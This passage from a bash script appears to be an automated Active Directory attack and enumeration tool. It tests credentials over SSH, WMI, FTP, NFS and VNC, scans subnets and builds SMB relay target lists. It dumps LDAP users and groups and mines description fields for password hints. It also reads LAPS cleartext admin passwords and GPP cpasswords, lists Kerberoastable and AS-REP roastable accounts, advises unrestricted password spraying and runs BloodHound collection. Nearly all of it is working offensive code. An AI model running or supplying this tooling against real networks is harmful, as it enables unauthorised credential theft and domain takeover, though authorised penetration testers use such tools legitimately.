        ok "MSSQL (1433) not open on ${TARGET_IP} — skipping"
    fi

    # ── SSH ──
    if _popen 22 "$tports"; then
        info "Testing SSH on ${TARGET_IP}..."
        _nxc_test ssh "$TARGET_IP" "${vdir}/ssh_nxc.txt" && { found "SSH auth success on ${TARGET_IP}"; any_ok=1; }
        if command -v sshpass &>/dev/null && [[ -n "$AD_PASS" ]]; then
            cmd "sshpass -p '${AD_PASS}' ssh -o StrictHostKeyChecking=no ${AD_USER}@${TARGET_IP} id"
            sshpass -p "${AD_PASS}" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 \
                -o BatchMode=no "${AD_USER}@${TARGET_IP}" 'id' 2>&1 | head -3 | tee "${vdir}/ssh_fallback.txt" || true
            grep -q "uid=" "${vdir}/ssh_fallback.txt" 2>/dev/null && any_ok=1
        fi
    else
        ok "SSH (22) not open on ${TARGET_IP} — skipping"
    fi

    # ── WMI ──
    if _popen 135 "$tports"; then
        info "Testing WMI on ${TARGET_IP}..."
        _nxc_test wmi "$TARGET_IP" "${vdir}/wmi_nxc.txt" && { found "WMI auth success on ${TARGET_IP}"; any_ok=1; }
        if [[ $KRB_TGT -eq 1 ]]; then
            local _wmi_target="${DC_FQDN:-${TARGET_IP}}"
            cmd "impacket-wmiexec -k -no-pass -dc-ip ${DC_IP} ${DOMAIN}/${AD_USER}@${_wmi_target} hostname"
            KRB5CCNAME="$KRB5CCNAME" timeout 10 impacket-wmiexec \
                -k -no-pass -dc-ip "${DC_IP}" \
                "${DOMAIN}/${AD_USER}@${_wmi_target}" \
                'hostname' 2>&1 | head -5 | tee "${vdir}/wmi_fallback.txt" || true
            grep -qvE "^(ERROR|Traceback|usage:|\s*$|Impacket|\[-\])" "${vdir}/wmi_fallback.txt" 2>/dev/null && \
                grep -qvE "^\[" "${vdir}/wmi_fallback.txt" 2>/dev/null && \
                [[ -s "${vdir}/wmi_fallback.txt" ]] && any_ok=1
        elif [[ -n "$AD_PASS" ]]; then
            cmd "impacket-wmiexec ${DOMAIN}/${AD_USER}:'${AD_PASS}'@${TARGET_IP} hostname"
            timeout 10 impacket-wmiexec "${DOMAIN}/${AD_USER}:${AD_PASS}@${TARGET_IP}" \
                'hostname' 2>&1 | head -5 | tee "${vdir}/wmi_fallback.txt" || true
            grep -qvE "^(ERROR|Traceback|usage:|\s*$|Impacket|\[-\])" "${vdir}/wmi_fallback.txt" 2>/dev/null && \
                grep -qvE "^\[" "${vdir}/wmi_fallback.txt" 2>/dev/null && \
                [[ -s "${vdir}/wmi_fallback.txt" ]] && any_ok=1
        fi
    else
        ok "WMI/RPC (135) not open on ${TARGET_IP} — skipping"
    fi

    # ── FTP ──
    if _popen 21 "$tports"; then
        info "Testing FTP on ${TARGET_IP}..."
        _nxc_test ftp "$TARGET_IP" "${vdir}/ftp_nxc.txt" && { found "FTP auth success on ${TARGET_IP}"; any_ok=1; }
        curl -u "${AD_USER}:${AD_PASS:-notset}" "ftp://${TARGET_IP}/" --list-only \
            --connect-timeout 5 --max-time 10 2>/dev/null | head -5 | tee "${vdir}/ftp_fallback.txt" || true
        grep -qvE "(curl:|Failed|refused|error|timed out)" "${vdir}/ftp_fallback.txt" 2>/dev/null && \
            [[ -s "${vdir}/ftp_fallback.txt" ]] && any_ok=1
    else
        ok "FTP (21) not open on ${TARGET_IP} — skipping"
    fi

    # ── NFS ──
    if _popen 2049 "$tports"; then
        info "Testing NFS on ${TARGET_IP}..."
        if [[ -n "$NTLM_HASH" ]]; then
            cmd "$NXC nfs ${TARGET_IP} -u ${AD_USER} -H ${NTLM_HASH}"
            timeout 15 $NXC nfs "$TARGET_IP" -u "$AD_USER" -H "$NTLM_HASH" 2>/dev/null | tee "${vdir}/nfs_nxc.txt" || true
        else
            cmd "$NXC nfs ${TARGET_IP} -u ${AD_USER} -p '${AD_PASS}'"
            timeout 15 $NXC nfs "$TARGET_IP" -u "$AD_USER" -p "$AD_PASS" 2>/dev/null | tee "${vdir}/nfs_nxc.txt" || true
        fi
        grep -qE '\[\+\]' "${vdir}/nfs_nxc.txt" 2>/dev/null && { found "NFS found on ${TARGET_IP}"; any_ok=1; }
        cmd "showmount -e ${TARGET_IP}"
        timeout 15 showmount -e "${TARGET_IP}" 2>/dev/null | tee "${vdir}/nfs_fallback.txt" || true
        grep -q "Export list" "${vdir}/nfs_fallback.txt" 2>/dev/null && {
            invest "NFS exports found — see ${vdir}/nfs_fallback.txt"
            any_ok=1
        }
    else
        ok "NFS (2049) not open on ${TARGET_IP} — skipping"
    fi

    # ── VNC ──
    if _popen 5900 "$tports"; then
        info "Testing VNC on ${TARGET_IP}..."
        if [[ -n "$NTLM_HASH" ]]; then
            cmd "$NXC vnc ${TARGET_IP} -u ${AD_USER} -H ${NTLM_HASH}"
            timeout 10 $NXC vnc "$TARGET_IP" -u "$AD_USER" -H "$NTLM_HASH" 2>/dev/null | tee "${vdir}/vnc_nxc.txt" || true
        else
            cmd "$NXC vnc ${TARGET_IP} -u ${AD_USER} -p '${AD_PASS}'"
            timeout 10 $NXC vnc "$TARGET_IP" -u "$AD_USER" -p "$AD_PASS" 2>/dev/null | tee "${vdir}/vnc_nxc.txt" || true
        fi
        grep -qE '\[\+\]' "${vdir}/vnc_nxc.txt" 2>/dev/null && { found "VNC found on ${TARGET_IP}"; any_ok=1; }
        invest "VNC (5900) open on ${TARGET_IP} — manual auth test may be needed"
    else
        ok "VNC (5900) not open on ${TARGET_IP} — skipping"
    fi

    # ── Kerberos TGT ── obtain a ticket for the impacket tools even when password
    # auth already works (KRB_TGT), without forcing system tools onto Kerberos.
    if [[ $KRB_TGT -eq 0 ]]; then
        info "Testing Kerberos (getTGT) against ${DC_IP}..."
        _obtain_tgt || true
    fi

    # ── If TARGET != DC, also test SMB on DC for relay-list completeness ──
    if [[ "$TARGET_IP" != "$DC_IP" ]]; then
        info "Testing SMB on DC (${DC_IP}) for signing check..."
        _nxc_test smb "$DC_IP" "${vdir}/smb_dc_nxc.txt" || true
    fi

    # ── Summary ──
    if [[ $AUTH_OK -eq 1 ]]; then
        result "1" "Credential Validation" "OK" "LDAP auth succeeded — enumeration proceeding"
    elif [[ $any_ok -eq 1 ]]; then
        AUTH_OK=1
        result "1" "Credential Validation" "OK" "Some protocols succeeded — enumeration proceeding"
        invest "LDAP auth failed but other protocols succeeded — LDAP-specific checks may be limited"
    else
        result "1" "Credential Validation" "NOT_VULN" "INVALID CREDENTIALS — all auth attempts failed"
        found "All authentication attempts failed"
    fi
}

# ─── Check 2: DC / DNS Resolution ────────────────────────────────────────────
check_dns() {
    section "2. DC / DNS Resolution"
    local vdir="${OUTDIR}/00-validation"

    # Save SRV record output for reference regardless
    cmd "nslookup -type=SRV _ldap._tcp.${DOMAIN} ${DC_IP}"
    nslookup -type=SRV "_ldap._tcp.${DOMAIN}" "${DC_IP}" 2>/dev/null | tee "${vdir}/dns_srv.txt"

    # DC_FQDN already set and verified by preflight_check — skip re-discovery
    if [[ -n "$DC_FQDN" && "$DC_FQDN" != "$DC_IP" ]]; then
        ok "DC FQDN (from pre-flight): ${DC_FQDN}"
        echo "$DC_FQDN" > "${vdir}/dc_fqdn.txt"
        result "2" "DC DNS Resolution" "OK" "DC FQDN: ${DC_FQDN}"
        return
    fi

    # Fallback discovery (runs only if preflight failed to set DC_FQDN)
    DC_FQDN=$(grep -oP "svr hostname = \K[^\s.]+" "${vdir}/dns_srv.txt" 2>/dev/null | head -1)
    [[ -z "$DC_FQDN" ]] && \
        DC_FQDN=$(grep -oP "service = \d+ \d+ \d+ \K\S+" "${vdir}/dns_srv.txt" 2>/dev/null | head -1 | sed 's/\.$//')

    if [[ -n "$DC_FQDN" ]]; then
        [[ "$DC_FQDN" != *"."* ]] && DC_FQDN="${DC_FQDN}.${DOMAIN}"
        ok "DC FQDN: ${DC_FQDN}"
        echo "$DC_FQDN" > "${vdir}/dc_fqdn.txt"
        result "2" "DC DNS Resolution" "OK" "DC FQDN: ${DC_FQDN}"
    else
        DC_FQDN=$(host "${DC_IP}" "${DC_IP}" 2>/dev/null | grep "domain name pointer" | awk '{print $NF}' | sed 's/\.$//')
        if [[ -n "$DC_FQDN" ]]; then
            ok "DC FQDN (PTR): ${DC_FQDN}"
            result "2" "DC DNS Resolution" "OK" "DC FQDN via PTR: ${DC_FQDN}"
        else
            invest "DC FQDN not resolved — Kerberos attacks requiring FQDN need -target set manually"
            DC_FQDN="${DC_IP}"
            result "2" "DC DNS Resolution" "INVESTIGATE" "FQDN unresolved — Kerberos may need manual target"
        fi
    fi
}

# ─── Check 3: Network / Host Discovery ───────────────────────────────────────
check_network() {
    section "3. Network / Host Discovery"
    if [[ -z "$SUBNET" ]]; then
        invest "No -s SUBNET provided — skipping host discovery"
        result "3" "Network Discovery" "SKIP" "No subnet"
        return
    fi

    check_tool nmap || { result "3" "Network Discovery" "SKIP" "nmap not found"; return; }

    local ndir="${OUTDIR}/01-network"

    info "Ping sweep: ${SUBNET}"
    cmd "nmap -sn ${NMAP_OPTS[*]} ${SUBNET} -oG ${ndir}/ping_sweep.txt"
    nmap -sn "${NMAP_OPTS[@]}" "${SUBNET}" -oG "${ndir}/ping_sweep.txt" 2>/dev/null
    grep "Up" "${ndir}/ping_sweep.txt" 2>/dev/null | awk '{print $2}' > "${ndir}/live_hosts.txt"
    local host_count; host_count=$(wc -l < "${ndir}/live_hosts.txt" 2>/dev/null || echo 0)
    ok "${host_count} live hosts found"

    info "Port scan on live hosts..."
    cmd "nmap -iL ${ndir}/live_hosts.txt --open -p 22,80,88,135,139,389,443,445,636,1433,3268,3269,3389,5985,8080 ${NMAP_OPTS[*]} -oN ${ndir}/port_scan.txt"
    nmap -iL "${ndir}/live_hosts.txt" --open \
        -p 22,80,88,135,139,389,443,445,636,1433,3268,3269,3389,5985,8080 \
        "${NMAP_OPTS[@]}" -oN "${ndir}/port_scan.txt" 2>/dev/null

    info "NXC SMB banner sweep..."
    cmd "$NXC smb ${SUBNET}"
    $NXC smb "${SUBNET}" 2>/dev/null | tee "${ndir}/nxc_smb_hosts.txt"

    info "SMB signing check (relay target list)..."
    cmd "$NXC smb ${SUBNET} --gen-relay-list ${ndir}/relay_targets.txt"
    $NXC smb "${SUBNET}" --gen-relay-list "${ndir}/relay_targets.txt" 2>/dev/null || true

    if [[ -s "${ndir}/relay_targets.txt" ]]; then
        local relay_count; relay_count=$(wc -l < "${ndir}/relay_targets.txt")
        found "SMB signing disabled on ${relay_count} host(s) — ${ndir}/relay_targets.txt"
        result "3" "Network Discovery" "VULNERABLE" "SMB relay targets: ${relay_count} hosts"
    else
        ok "All hosts have SMB signing enabled — no relay targets"
        result "3" "Network Discovery" "OK" "${host_count} live hosts, no relay targets"
    fi
}

# ─── LDAP gate ───────────────────────────────────────────────────────────────
ldap_gate() {
    [[ $AUTH_OK -eq 0 ]] && { invest "Skipping — authentication failed"; return 1; }
    return 0
}

# ─── Rerun mode (-R) ─────────────────────────────────────────────────────────
# Stand-in for a check that -R is skipping: prints why, and emits the same single
# `result` row the real check would have (so print_summary's count stays complete).
_rerun_skip() {
    local num="$1" name="$2"
    section "${num}. ${name} (SKIPPED — rerun mode)"
    ok "Unchanged by credentials — reusing results from ${RERUN_FROM}"
    result "$num" "$name" "SKIP" "rerun mode (-R) — see ${RERUN_FROM}"
}

# Nothing is copied into the new OUTDIR for a skipped check — that would leave
# duplicate files lying around for you to stumble over while searching this run's
# output. Skipped checks' artifacts stay where they are, in RERUN_FROM; _rerun_skip
# already prints that path. This only reads (never writes) RERUN_FROM to recover the
# two globals (CONSTRAINED_ACCT/SPN, GPP_CPASS) that feed print_summary's next-steps
# block, since the checks that normally set those globals don't run in rerun mode.
_rerun_recover_globals() {
    [[ -z "$RERUN_FROM" ]] && return

    # Recover CONSTRAINED_ACCT/SPN from the prior run's delegation_all.txt (same
    # \bconstrained match check_delegation uses — see its comment on why \b excludes
    # "Unconstrained").
    local deleg_file="${RERUN_FROM}/07-delegation/delegation_all.txt"
    if [[ -f "$deleg_file" ]]; then
        local constrained
        constrained=$(grep -iE "\bconstrained" "$deleg_file" 2>/dev/null || true)
        if [[ -n "$constrained" ]]; then
            CONSTRAINED_ACCT=$(echo "$constrained" | head -1 | awk '{print $1}')
            CONSTRAINED_SPN=$(echo "$constrained" | head -1 | grep -oE '[A-Za-z0-9]+/[^[:space:]]+' | head -1)
        fi
    fi
    # Recover GPP_CPASS from the prior run's nxc GPP module output.
    GPP_CPASS=$(grep -ohiP 'cpassword="\K[^"]+' \
        "${RERUN_FROM}/05-shares/gpp_password.txt" \
        "${RERUN_FROM}/05-shares/gpp_autologin.txt" 2>/dev/null | head -1)
}

# ════════════════════════════════════════════════════════════════════════════
# GROUP B — LDAP / AD ENUMERATION
# ════════════════════════════════════════════════════════════════════════════

check_password_policy() {
    section "4. Password Policy"
    ldap_gate || { result "4" "Password Policy" "SKIP" "auth failed"; return; }

    local ldir="${OUTDIR}/02-ldap"
    local pass_flag=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pass_flag=(-H "$NTLM_HASH")
    [[ $USE_KERBEROS -eq 1 ]] && pass_flag=(-k)
    cmd "$NXC ldap ${DC_IP} -u $AD_USER $(_auth_show) --pass-pol"
    KRB5CCNAME="$KRB5CCNAME" $NXC ldap "${DC_IP}" -u "$AD_USER" "${pass_flag[@]}" \
        --pass-pol 2>/dev/null | tee "${ldir}/password_policy.txt"

    local threshold
    threshold=$(grep -iE "Lockout Threshold" "${ldir}/password_policy.txt" 2>/dev/null | grep -oP '\d+' | head -1)

    if [[ -z "$threshold" ]]; then
        invest "Could not parse lockout threshold — review ${ldir}/password_policy.txt manually"
        result "4" "Password Policy" "INVESTIGATE" "Threshold unparseable"
    elif [[ "$threshold" -eq 0 ]]; then
        invest "Lockout threshold = 0 — password spraying is unrestricted"
        result "4" "Password Policy" "INVESTIGATE" "Lockout=0 — spray freely"
    else
        ok "Lockout threshold = ${threshold} — limit spraying to $((threshold - 1)) attempts per user"
        result "4" "Password Policy" "OK" "Lockout threshold: ${threshold}"
    fi
}

check_users() {
    section "5. User Enumeration"
    ldap_gate || { result "5" "User Enumeration" "SKIP" "auth failed"; return; }

    local ldir="${OUTDIR}/02-ldap"
    local pass_flag=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pass_flag=(-H "$NTLM_HASH")
    [[ $USE_KERBEROS -eq 1 ]] && pass_flag=(-k)

    info "NXC user dump..."
    cmd "$NXC ldap ${DC_IP} -u $AD_USER $(_auth_show) --users"
    KRB5CCNAME="$KRB5CCNAME" $NXC ldap "${DC_IP}" -u "$AD_USER" "${pass_flag[@]}" \
        --users 2>/dev/null | tee "${ldir}/users_nxc.txt"
    cmd "$NXC ldap ${DC_IP} -u $AD_USER $(_auth_show) --active-users"
    KRB5CCNAME="$KRB5CCNAME" $NXC ldap "${DC_IP}" -u "$AD_USER" "${pass_flag[@]}" \
        --active-users 2>/dev/null | tee "${ldir}/users_active.txt"

    local user_vuln=0

    if [[ -n "$AD_PASS" || $KRB_TGT -eq 1 ]]; then
        info "LDAP user dump..."
        _ldapsearch -b "${DC_BASE}" "(objectClass=user)" sAMAccountName displayName \
            2>/dev/null | tee "${ldir}/users_ldap.txt"

        info "Hunting credential hints in description fields..."
        _ldapsearch -b "${DC_BASE}" "(&(objectClass=user)(description=*))" \
            sAMAccountName description 2>/dev/null | tee "${ldir}/users_descriptions.txt"

        local hits
        hits=$(grep -E "^description:" "${ldir}/users_descriptions.txt" 2>/dev/null | \
            grep -iE "pass|pwd|cred|secret|temp|welcome|admin|P@ss" || true)
        if [[ -n "$hits" ]]; then
            found "Credential hints in LDAP description fields:"
            echo "$hits" | while IFS= read -r l; do invest "  $l"; done
            user_vuln=1
        fi

        # Build clean username list from the LDAP dump
        grep -oP "^sAMAccountName: \K\S+" "${ldir}/users_ldap.txt" 2>/dev/null | sort -u \
            > "${ldir}/userlist.txt" || true
    fi

    # Fallback (works in EVERY auth mode, incl. pass-the-hash with no Kerberos TGT):
    # derive the username list from nxc --users output, which already ran above.
    # ldapsearch can't bind with an NT hash, so without a ticket the block above is
    # skipped — nxc is the only source. Format varies by netexec version, so parse
    # best-effort: proto host port HOSTNAME <username> ...  (field 5).
    if [[ ! -s "${ldir}/userlist.txt" ]]; then
        grep -aE '^(LDAP|SMB)[[:space:]]' "${ldir}/users_nxc.txt" 2>/dev/null \
            | grep -vE '(\[\*\]|\[\+\]|\[-\]|-Username-|Total records returned)' \
            | awk '{print $5}' \
            | grep -E '^[A-Za-z0-9._$-]+$' | grep -vE '^-|-$' \
            | sort -u > "${ldir}/userlist.txt" 2>/dev/null || true
        [[ -s "${ldir}/userlist.txt" ]] && \
            info "Username list (parsed from nxc output): ${ldir}/userlist.txt ($(wc -l < "${ldir}/userlist.txt") entries)"
    else
        [[ -s "${ldir}/userlist.txt" ]] && \
            info "Username list: ${ldir}/userlist.txt ($(wc -l < "${ldir}/userlist.txt") entries)"
    fi

    # Description-field credential hunt also runs against nxc --users output (the
    # description column is included there), so a juicy description is caught even
    # when LDAP ldapsearch was unavailable. Noisier than the LDAP path — flagged to
    # verify by hand, and obvious non-secret columns are filtered out.
    local nxc_desc_hits
    nxc_desc_hits=$(grep -aiE 'pass|cred|secret|welcome|P@ss' "${ldir}/users_nxc.txt" 2>/dev/null \
        | grep -viE '(\[\*\]|\[\+\]|\[-\]|badpwdcount|pwdLastSet|-Username-|Total records)' || true)
    if [[ -n "$nxc_desc_hits" ]]; then
        found "Possible credential hints in nxc user output (verify by hand):"
        echo "$nxc_desc_hits" | head -20 | while IFS= read -r l; do invest "  $l"; done
        user_vuln=1
    fi

    if [[ $user_vuln -eq 1 ]]; then
        result "5" "User Enumeration" "VULNERABLE" "Credential hints in user description fields"
    else
        result "5" "User Enumeration" "OK" "Users enumerated — ${ldir}/users_nxc.txt"
    fi
}

check_groups() {
    section "6. Group Enumeration"
    ldap_gate || { result "6" "Group Enumeration" "SKIP" "auth failed"; return; }

    local ldir="${OUTDIR}/02-ldap"
    local pass_flag=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pass_flag=(-H "$NTLM_HASH")
    [[ $USE_KERBEROS -eq 1 ]] && pass_flag=(-k)

    cmd "$NXC ldap ${DC_IP} -u $AD_USER $(_auth_show) --groups"
    KRB5CCNAME="$KRB5CCNAME" $NXC ldap "${DC_IP}" -u "$AD_USER" "${pass_flag[@]}" \
        --groups 2>/dev/null | tee "${ldir}/groups_nxc.txt"

    if [[ -n "$AD_PASS" || $USE_KERBEROS -eq 1 ]]; then
        local rpc_target rpc_auth
        if [[ $USE_KERBEROS -eq 1 ]]; then
            rpc_target="${DC_FQDN:-${DC_IP}}"
            rpc_auth="-k"
        else
            rpc_target="${DC_IP}"
            rpc_auth="-U ${DOMAIN}/${AD_USER}%${AD_PASS}"
        fi

        cmd "rpcclient $(_auth_show) ${rpc_target} -c enumdomgroups"
        rpcclient $rpc_auth "$rpc_target" \
            -c "enumdomgroups" 2>/dev/null | tee "${ldir}/groups_rpc.txt"

        # Resolve Domain Admins members.
        # NOTE: do NOT use rpcclient `lookupnames 'Domain Admins'` — rpcclient's -c
        # parser splits on whitespace and ignores the quotes, so the spaced group name
        # resolves as two names ("Domain", "Admins") and always fails. Use LDAP's member
        # attribute (reliable in password or GSSAPI mode); fall back to the well-known
        # Domain Admins RID 512 via rpcclient.
        info "Resolving Domain Admins members..."
        _ldapsearch -b "${DC_BASE}" "(&(objectClass=group)(cn=Domain Admins))" member \
            2>/dev/null | tee "${ldir}/da_members.txt" >/dev/null
        local da_count
        da_count=$(grep -c '^member:' "${ldir}/da_members.txt" 2>/dev/null); da_count=${da_count:-0}

        if [[ "$da_count" -eq 0 ]] && command -v rpcclient &>/dev/null; then
            # LDAP returned nothing — fall back to rpcclient with the fixed RID 512.
            cmd "rpcclient $(_auth_show) ${rpc_target} -c \"querygroupmem 512\""
            rpcclient $rpc_auth "$rpc_target" \
                -c "querygroupmem 512" 2>/dev/null | tee "${ldir}/da_members.txt"
            da_count=$(grep -c 'rid:' "${ldir}/da_members.txt" 2>/dev/null); da_count=${da_count:-0}
        fi

        if [[ "$da_count" -gt 0 ]]; then
            found "Domain Admins: ${da_count} member(s) — ${ldir}/da_members.txt"
            grep -E '^member:|rid:' "${ldir}/da_members.txt" 2>/dev/null | while IFS= read -r m; do invest "  $m"; done
        else
            invest "Domain Admins membership could not be resolved — check ${ldir}/da_members.txt"
        fi
    fi

    result "6" "Group Enumeration" "OK" "Groups enumerated"
}

check_computers() {
    section "7. Computer Enumeration"
    ldap_gate || { result "7" "Computer Enumeration" "SKIP" "auth failed"; return; }

    local ldir="${OUTDIR}/02-ldap"
    local pass_flag=(-p "$AD_PASS"); [[ -n "$NTLM_HASH" ]] && pass_flag=(-H "$NTLM_HASH")
    [[ $USE_KERBEROS -eq 1 ]] && pass_flag=(-k)

    if [[ -n "$AD_PASS" || $KRB_TGT -eq 1 ]]; then
        _ldapsearch -b "${DC_BASE}" "(objectClass=computer)" \
            sAMAccountName dNSHostName operatingSystem \
            2>/dev/null | tee "${ldir}/computers.txt"

        local comp_count; comp_count=$(grep -c "^sAMAccountName:" "${ldir}/computers.txt" 2>/dev/null); comp_count=${comp_count:-0}
        ok "${comp_count} computer account(s) found"

        info "OS breakdown:"
        grep "^operatingSystem:" "${ldir}/computers.txt" 2>/dev/null | \
            sed 's/operatingSystem: //' | sort | uniq -c | sort -rn | \
            while IFS= read -r l; do invest "  $l"; done
    else
        KRB5CCNAME="$KRB5CCNAME" $NXC ldap "${DC_IP}" -u "$AD_USER" "${pass_flag[@]}" \
            2>/dev/null | tee "${ldir}/computers.txt"
    fi

    result "7" "Computer Enumeration" "OK" "Computers enumerated"
}

check_spn_preauth() {
    section "8. SPN / Pre-auth Account Enumeration"
    ldap_gate || { result "8" "SPN Pre-auth" "SKIP" "auth failed"; return; }

    local ldir="${OUTDIR}/02-ldap"
    if [[ -z "$AD_PASS" && $KRB_TGT -eq 0 ]]; then
        invest "LDAP queries require password or Kerberos ticket — skipping SPN ldapsearch"
        return
    fi

    _ldapsearch -b "${DC_BASE}" "(&(objectClass=user)(servicePrincipalName=*))" \
        sAMAccountName servicePrincipalName 2>/dev/null | tee "${ldir}/spn_accounts.txt"

    _ldapsearch -b "${DC_BASE}" \
        "(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" \
        sAMAccountName 2>/dev/null | tee "${ldir}/asrep_accounts.txt"

    local spn_count asrep_count
    spn_count=$(grep -c "^sAMAccountName:" "${ldir}/spn_accounts.txt" 2>/dev/null); spn_count=${spn_count:-0}
    asrep_count=$(grep -c "^sAMAccountName:" "${ldir}/asrep_accounts.txt" 2>/dev/null); asrep_count=${asrep_count:-0}

    [[ "$spn_count"   -gt 0 ]] && invest "${spn_count} Kerberoastable account(s) — hashes captured in check 10"
    [[ "$asrep_count" -gt 0 ]] && invest "${asrep_count} AS-REP roastable account(s) — hashes captured in check 11"

    result "8" "SPN Pre-auth" "OK" "Kerberoastable:${spn_count} AS-REP:${asrep_count}"
}

# enum4linux-ng raw cross-check — runs a full authenticated sweep (-A: users,
# groups, shares, policy, OS, RID cycling) and saves the whole output for manual
# comparison against the LDAP/nxc findings above. Deliberately unparsed (OK row,
# not INVESTIGATE) so it never inflates the summary's verify-by-hand count.
# enum4linux-ng only accepts plaintext creds — no PTH / Kerberos ticket — so it
# SKIPs in hash/Kerberos mode rather than saving misleading output.
# LAPS readability + fine-grained password policies (PSOs). Uses _ldapsearch (reliable
# across auth modes) rather than guessing nxc module names. Read-only.
check_laps_pso() {
    section "7b. LAPS / Fine-Grained Password Policies"
    ldap_gate || { result "29" "LAPS" "SKIP" "auth failed"; return; }
    if [[ -z "$AD_PASS" && $KRB_TGT -eq 0 ]]; then
        result "29" "LAPS" "SKIP" "need password or ticket for LDAP"
        return
    fi
    local ldir="${OUTDIR}/02-ldap"

    # LAPS — if the cleartext attribute is readable, that's local-admin creds.
    info "Checking LAPS readability (ms-Mcs-AdmPwd / msLAPS-Password)..."
    _ldapsearch -b "${DC_BASE}" "(ms-Mcs-AdmPwd=*)" ms-Mcs-AdmPwd sAMAccountName \
        2>/dev/null | tee "${ldir}/laps_legacy.txt" >/dev/null
    _ldapsearch -b "${DC_BASE}" "(msLAPS-Password=*)" msLAPS-Password sAMAccountName \
        2>/dev/null | tee "${ldir}/laps_new.txt" >/dev/null
    local laps_hits
    laps_hits=$(grep -hiE "ms-Mcs-AdmPwd:|msLAPS-Password:" "${ldir}/laps_legacy.txt" "${ldir}/laps_new.txt" 2>/dev/null || true)
    if [[ -n "$laps_hits" ]]; then
        found "LAPS passwords READABLE by this account (local admin creds):"
        echo "$laps_hits" | while IFS= read -r l; do invest "  $l"; done
        result "29" "LAPS" "VULNERABLE" "LAPS cleartext readable — see 02-ldap/laps_*.txt"
    else
        ok "No readable LAPS passwords (not deployed, or not readable by this account)"
        result "29" "LAPS" "NOT_VULN" "No readable LAPS"
    fi

    # Fine-grained password policies (PSOs) — can relax lockout for targeted accounts.
    info "Enumerating fine-grained password policies (PSOs)..."
    _ldapsearch -b "CN=Password Settings Container,CN=System,${DC_BASE}" \
        "(objectClass=msDS-PasswordSettings)" cn msDS-LockoutThreshold msDS-MinimumPasswordLength msDS-PSOAppliesTo \
        2>/dev/null | tee "${ldir}/pso.txt" >/dev/null
    local pso_hits
    pso_hits=$(grep -iE "^cn:|PSOAppliesTo:" "${ldir}/pso.txt" 2>/dev/null || true)
    if [[ -n "$pso_hits" ]]; then
        invest "Fine-grained password policy object(s) present (see 02-ldap/pso.txt):"
        echo "$pso_hits" | while IFS= read -r l; do invest "  $l"; done
        result "30" "PSO" "INVESTIGATE" "Fine-grained password policies present"
    else
        ok "No fine-grained password policies (PSOs) found"
        result "30" "PSO" "OK" "None"
    fi
}

check_enum4linux_ng() {
    section "8b. enum4linux-ng Cross-Check"
    ldap_gate || { result "23" "enum4linux-ng" "SKIP" "auth failed"; return; }
    check_tool enum4linux-ng || { result "23" "enum4linux-ng" "SKIP" "not found (optional)"; return; }

    local ldir="${OUTDIR}/02-ldap"

    # enum4linux-ng flags: domain is -w (NOT -d — that's the 'detailed' toggle, no arg),
    # and the target host is the trailing positional. Auth is -p (password) | -H (NT hash,
    # pass-the-hash) | -K (Kerberos ccache file). Prefer password, then hash, then ticket.
    local -a e4_auth; local e4_show
    if [[ -n "$AD_PASS" ]]; then
        e4_auth=(-p "$AD_PASS"); e4_show="-p '${AD_PASS}'"
    elif [[ -n "$NTLM_HASH" ]]; then
        e4_auth=(-H "$NTLM_HASH"); e4_show="-H ${NTLM_HASH}"
    elif [[ $KRB_TGT -eq 1 && -n "$KRB5CCNAME" ]]; then
        e4_auth=(-K "$KRB5CCNAME"); e4_show="-K ${KRB5CCNAME}"
    else
        result "23" "enum4linux-ng" "SKIP" "no usable credential"
        return
    fi

    info "Full authenticated sweep (users/groups/shares/policy/OS/RID)..."
    cmd "enum4linux-ng -A -w $DOMAIN -u $AD_USER ${e4_show} ${DC_IP}"
    enum4linux-ng -A -w "$DOMAIN" -u "$AD_USER" "${e4_auth[@]}" \
        "${DC_IP}" 2>/dev/null | tee "${ldir}/enum4linux-ng.txt" || true

    invest "Cross-check enum4linux-ng output by hand: ${ldir}/enum4linux-ng.txt"
    result "23" "enum4linux-ng" "OK" "cross-check saved to 02-ldap/enum4linux-ng.txt"
}

# ════════════════════════════════════════════════════════════════════════════
# GROUP C — BLOODHOUND
# ════════════════════════════════════════════════════════════════════════════

collect_bloodhound() {
    section "9. BloodHound Collection"
    ldap_gate || { result "9" "BloodHound" "SKIP" "auth failed"; return; }
    check_tool bloodhound-ce-python || { result "9" "BloodHound" "SKIP" "bloodhound-ce-python not found"; return; }

    local bdir="${OUTDIR}/03-bloodhound"
    # bloodhound-ce-python needs the DC FQDN for -dc (SPN/LDAP), not the bare IP.
    if [[ -z "$DC_FQDN" || "$DC_FQDN" == "$DC_IP" ]]; then
        invest "BloodHound needs the DC FQDN (-dc) — none discovered; skipping"
        result "9" "BloodHound" "SKIP" "no DC FQDN"
        return
    fi

    # Build auth args once (system-tool family: prefer password/NTLM; -k only in the
    # pure-Kerberos fallback). Reused for both the All and the DCOnly retry pass.
    local -a auth_args; local auth_show
    if [[ $USE_KERBEROS -eq 1 ]]; then
        auth_args=(-u "$AD_USER" -k --no-pass)
        auth_show="-u $AD_USER -k --no-pass"
    elif [[ -n "$NTLM_HASH" ]]; then
        auth_args=(-u "$AD_USER" --hashes ":${NTLM_HASH}")
        auth_show="-u $AD_USER --hashes :${NTLM_HASH}"
    else
        auth_args=(-u "$AD_USER" -p "$AD_PASS")
        auth_show="-u $AD_USER -p '${AD_PASS}'"
    fi

    # Try -c All first. Over a tunnel (ligolo) the All sweep opens per-computer SMB
    # sessions and re-resolves SIDs mid-stream, which the pivot often resets
    # (ConnectionResetError) before a zip is written. If All yields no zip, retry with
    # -c DCOnly: LDAP to the DC alone, no per-host SMB — far fewer connections, so it
    # survives the tunnel. DCOnly keeps the ACL / attack-path graph; it only drops the
    # session / local-admin data, which is unreliable over a tunnel anyway.
    local method zip_file=""
    for method in All DCOnly; do
        [[ "$method" == DCOnly ]] && \
            invest "No zip from -c All (tunnel reset / collection error) — retrying with -c DCOnly..."
        info "Collecting with bloodhound-ce-python (-c ${method})..."
        cmd "bloodhound-ce-python ${auth_show} -d $DOMAIN -dc $DC_FQDN -ns $DC_IP -c ${method} --zip"
        ( cd "$bdir" && KRB5CCNAME="$KRB5CCNAME" bloodhound-ce-python \
            "${auth_args[@]}" -d "$DOMAIN" -dc "$DC_FQDN" -ns "$DC_IP" \
            -c "$method" --zip 2>&1 | tee "collection_${method}.log" )
